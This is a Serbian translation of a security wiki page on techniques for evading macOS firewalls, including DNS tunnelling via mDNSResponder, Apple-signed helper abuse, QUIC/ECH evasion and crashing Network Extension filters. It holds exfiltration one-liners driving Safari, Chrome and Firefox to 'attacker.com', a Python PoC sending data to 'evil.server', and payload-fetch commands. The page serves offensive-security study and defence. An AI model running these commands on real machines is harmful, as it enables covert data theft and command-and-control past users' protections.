# <span class="translation-source-anchor" id="zaobilaženje-firewall-a-na-macos-u"></span><span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Zaobilaženje macOS zaštitnih zidova

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Pronađene tehnike

Sledeće tehnike su se pokazale efikasnim u nekim macOS aplikacijama za zaštitni zid.

### <span class="translation-source-anchor" id="zloupotreba-whitelist-imena"></span><span class="translation-source-anchor" id="abusing-whitelist-names"></span>Zloupotreba naziva sa liste dozvoljenih

- Na primer, imenovanje malvera po poznatim macOS procesima kao što je **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Simulirani klik

- Ako zaštitni zid zatraži dozvolu od korisnika, neka malver **klikne na „Dozvoli“**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Korišćenje binarnih datoteka koje je potpisao Apple**

- Kao što je **`curl`**, ali i drugi programi poput **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Poznati Apple domeni

Zaštitni zid možda dozvoljava veze sa poznatim Apple domenima kao što su **`apple.com`** ili **`icloud.com`**. iCloud bi mogao da se koristi kao C2.

### <span class="translation-source-anchor" id="generičko-zaobilaženje"></span><span class="translation-source-anchor" id="generic-bypass"></span>Opšte zaobilaženje

Neke ideje za isprobavanje zaobilaženja zaštitnih zidova

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Provera dozvoljenog saobraćaja

Poznavanje dozvoljenog saobraćaja pomoći će vam da prepoznate potencijalno dozvoljene domene ili aplikacije kojima je dozvoljen pristup njima

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Zloupotreba DNS-a

Na macOS-u proces **ne** komunicira direktno sa DNS serverom. Razrešavanje imena posreduje **`mDNSResponder`** (`/usr/sbin/mDNSResponder`) preko **XPC-a** — to je sistemski demon koji je potpisao Apple, pa svaki upit na računaru napušta host kao saobraćaj **od `mDNSResponder`-a**, a ne od procesa koji je pokrenuo upit. Zato zaštitni zidovi obično bezuslovno veruju tom demonu — njegovo blokiranje bi onemogućilo razrešavanje imena za ceo sistem.<sup>[[1]](#references)</sup>

Zbog toga DNS ostaje otvoren kanal čak i kada zaštitni zid blokira sopstvene sokete zlonamernog softvera:<sup>[[1]](#references)</sup>

1. Zlonamerni softver pokušava da se poveže sa `evil.com`. Zaštitni zid ispituje njegovu **sopstvenu** odlaznu vezu i **blokira** je.
2. Umesto toga, zlonamerni softver preko XPC-a traži od `mDNSResponder`-a da **razreši** `evil.com`.
3. Zaštitni zid ispituje nastali upit, vidi da je njegov izvor pouzdani razrešavač koji je potpisao Apple i **dozvoljava ga**.
4. Upit stiže do DNS servera — a ako napadač upravlja autoritativnim serverom za `evil.com`, kontroliše oba kraja komunikacije.

Pošto napadač poseduje tu zonu, nikakva „veza“ nije potrebna: podaci se krijumčare unutar **upitnih oznaka** (npr. `<encoded-chunk>.evil.com`), a komande se vraćaju unutar **zapisa odgovora** (TXT, A, CNAME…), što predstavlja klasično DNS tunelovanje preko procesa koji je u potpunosti na beloj listi.

Svaki neprivilegovani proces može direktno da upravlja demonom, što je jednostavan način da se potvrdi da je putanja otvorena:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="preko-browser-aplikacija"></span><span class="translation-source-anchor" id="via-browser-apps"></span>Preko aplikacija pregledača

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="putem-ubacivanja-koda-u-procese"></span><span class="translation-source-anchor" id="via-processes-injections"></span>Putem ubacivanja u procese

Ako možete **ubaciti kod u proces** kojem je dozvoljeno da se povezuje sa bilo kojim serverom, mogli biste zaobići zaštitu zaštitnog zida:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="nedavne-ranjivosti-za-zaobilaženje-macos-firewall-a-20232025"></span><span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Nedavne ranjivosti za zaobilaženje zaštitnog zida u macOS-u (2023–2025)

### <span class="translation-source-anchor" id="zaobilaženje-web-content-filter-a-screen-time--cve-2024-44206"></span><span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Zaobilaženje filtera veb-sadržaja (Screen Time) – **CVE-2024-44206**
U julu 2024. Apple je zakrpila kritičnu grešku u Safariju/WebKitu koja je narušavala sistemski filter „Web content filter“ koji koriste roditeljske kontrole Screen Time.
Posebno oblikovan URI (na primer, sa dvostruko URL-kodiranim „://“) nije prepoznat u ACL-u za Screen Time, ali ga WebKit prihvata, pa se zahtev šalje bez filtriranja. Zato svaki proces koji može da otvori URL (uključujući kod u sandboxu ili nepotpisani kod) može da pristupi domenima koje je korisnik ili MDM profil izričito blokirao.<sup>[[2]](#references)</sup>

Praktično testiranje (nezakrpljen sistem):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="greška-u-redosledu-pravila-packet-filter-pf-u-ranim-verzijama-macos-14-sonoma"></span><span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Greška u redosledu pravila Packet Filter (PF) u ranoj verziji macOS 14 „Sonoma“
Tokom beta ciklusa macOS 14, Apple je uneo regresiju u omotač u korisničkom prostoru oko **`pfctl`**.
Pravila dodata pomoću ključne reči `quick` (koju koriste mnogi VPN kill switch-evi) tiho su ignorisana, što je dovodilo do curenja saobraćaja čak i kada je VPN/firewall GUI prikazivao *blokirano*. Grešku je potvrdilo nekoliko VPN dobavljača, a ispravljena je u verziji RC 2 (build 23A344).<sup>[[6]](#references)</sup>

Brza provera curenja:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="zloupotreba-apple-signed-helper-services-legacy--pre-macos-112"></span><span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Zloupotreba pomoćnih servisa koje je potpisao Apple (nasleđeno – pre macOS 11.2)
Pre macOS 11.2, **`ContentFilterExclusionList`** je omogućavao da oko 50 Apple binarnih datoteka, kao što su **`nsurlsessiond`** i App Store, zaobiđu sve zaštitne zidove sa socket filterima implementirane pomoću okvira Network Extension (LuLu, Little Snitch itd.).
Malver je mogao jednostavno da pokrene izuzeti proces — ili da ubaci kod u njega — i da tuneluje sopstveni saobraćaj kroz socket koji je već bio dozvoljen. Apple je u potpunosti uklonio listu izuzetaka u macOS 11.2, ali ova tehnika je i dalje relevantna na sistemima koji se ne mogu nadograditi.<sup>[[3]](#references)</sup>

Primer dokaza koncepta (pre 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-za-zaobilaženje-network-extension-filtera-domena-macos-12"></span><span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH za zaobilaženje filtera domena u Network Extension-u (macOS 12+)
NEFilter Packet/Data Providers se oslanjaju na SNI/ALPN u TLS ClientHello poruci. Uz **HTTP/3 preko QUIC-a (UDP/443)** i **Encrypted Client Hello (ECH)**, SNI ostaje šifrovan, NetExt ne može da parsira tok, a pravila za imena hostova često podrazumevano dozvoljavaju protok, što malveru omogućava da pristupi blokiranim domenima bez korišćenja DNS-a.<sup>[[5]](#references)</sup>

Minimalni PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Ako su QUIC/ECH i dalje omogućeni, ovo je jednostavan način za zaobilaženje filtriranja imena hosta.

### <span class="translation-source-anchor" id="macos-15-sequoia-nestabilnost-network-extension-a-20242025"></span><span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Nestabilnost Network Extension-a u macOS 15 „Sequoia“ (2024–2025)
Rane verzije 15.0/15.1 izazivaju pad filtera **Network Extension** nezavisnih proizvođača (LuLu, Little Snitch, Defender, SentinelOne itd.). Kada se filter ponovo pokrene, macOS odbacuje svoja pravila za tokove, a mnogi proizvodi podrazumevano dozvoljavaju saobraćaj pri otkazu. Preplavljivanje filtera hiljadama kratkih UDP tokova (ili prisilno korišćenje QUIC/ECH-a) može više puta da izazove pad i otvori vremenski prozor za C2/iznošenje podataka, dok grafički interfejs i dalje prikazuje da je zaštitni zid pokrenut.<sup>[[4]](#references)</sup>

Brza reprodukcija (bezbedna laboratorijska mašina):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="saveti-za-alate-za-moderni-macos"></span><span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Saveti za korišćenje alata u modernom macOS-u

1. Pregledajte trenutna PF pravila koja generišu GUI zaštitni zidovi:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Nabrojte binarne fajlove koji već imaju ovlašćenje za *outgoing-network* (korisno za oslanjanje na njih):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Programski registrujte sopstveni filter sadržaja Network Extension u Objective-C/Swift-u.  
   Minimalni rootless PoC koji prosleđuje pakete na lokalni socket dostupan je u izvornom kodu projekta **LuLu** Patricka Wardlea.

## <span class="translation-source-anchor" id="reference"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [DEF CON 26 - Patrick Wardle - Vatra i led: pravljenje i probijanje macOS zaštitnih zidova](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Zaobilaženje Apple-ovog filtera veb-sadržaja omogućava neograničen pristup blokiranom sadržaju (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple uklanja macOS funkciju koja je aplikacijama omogućavala da zaobiđu bezbednost zaštitnog zida - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Problemi sa sajber-bezbednosnim proizvodima nakon ažuriranja macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Koristite mrežnu zaštitu da biste sprečili macOS veze sa zlonamernim sajtovima - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Greška u macOS 14 Sonoma zaštitnom zidu je ispravljena! - Mullvad VPN Blog](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
